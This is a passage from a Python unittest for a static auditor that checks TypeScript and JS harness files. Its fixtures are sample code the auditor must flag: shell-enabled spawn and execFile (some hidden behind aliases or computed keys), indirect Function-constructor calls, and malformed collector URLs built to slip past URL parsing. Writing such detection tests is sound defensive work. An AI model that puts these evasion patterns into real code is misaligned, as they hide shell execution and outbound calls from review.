            ("harness execFile computed opt", "web/src/a11y.chromium.mjs", "import { execFile } from 'node:child_process'\nimport { fileURLToPath } from 'node:url'\nconst sh = 'shell'; execFile(process.execPath, [fileURLToPath(import.meta.url), '--browser-document'], { [sh]: true })"),
            ("harness spawn shell true", "web/src/a11y.chromium.mjs", "import { spawn } from 'node:child_process'\nspawn('chromium', ['--version'], { shell: true })"),
            ("harness spawn alias", "web/src/a11y.chromium.mjs", "import { spawn } from 'node:child_process'\nconst s = spawn; s('chromium', ['--version'])"),
            ("harness jsx img ext", "web/src/FrontDoor.fixture.tsx", "export const C = ({ u }: { u: string }) => <img src={u} />"),
            ("harness jsx script tag", "web/src/FrontDoor.fixture.tsx", "export const C = () => <script src='/ok.js' />"),
            ("harness jsx spread", "web/src/FrontDoor.fixture.tsx", "import { StrictMode } from 'react'\nexport const C = (p: any) => <StrictMode {...p} />"),
            ("harness cast string loc replace", "web/src/FrontDoor.fixture.tsx", "export const f = () => { const loc: string = window.location as any; loc.replace('/x', '') }"),
            ("harness window.location alias", "web/src/FrontDoor.fixture.tsx", "export const f = () => { const l = window.location; return l }"),
            ("harness map.set dyn elem", "web/src/a11y.chromium.mjs", "const f = (fn, k) => { const m = new Map(); m.set('x', fn[k]); return m.get('x')('return 1')() }"),
            ("harness arr.push dyn elem", "web/src/a11y.chromium.mjs", "const f = (fn, k) => { const a = []; a.push(fn[k]); return a.pop()('return 1')() }"),
            ("harness whatwg single-slash", "web/src/a11y.browser.scan.ts", "export const u = 'https:/collector.example.edu/x'"),
            ("harness whatwg backslash", "web/src/a11y.browser.scan.ts", "export const u = 'https:\\\\collector.example.edu/x'"),
        ):
            with self.subTest(label):
                self.assertTrue(audit_ts_files(harness={path: src}), label)
        self.assertEqual(audit_ts_files(harness={
            "web/src/FrontDoor.fixture.tsx": "export const u = 'http://127.0.0.1:8000/api/health'\nexport const w = 'ws://localhost:8000/s'",
            "web/src/a11y.chromium.mjs": "import { pathToFileURL } from 'node:url'\nasync function f(session, file){ const url = pathToFileURL(file).href; await session('Network.setBlockedURLs', { urls: ['http://*', 'https://*', 'ws://*', 'wss://*'] }); await session('Page.navigate', { url }) }",
        }), [])


if __name__ == "__main__":
    unittest.main()
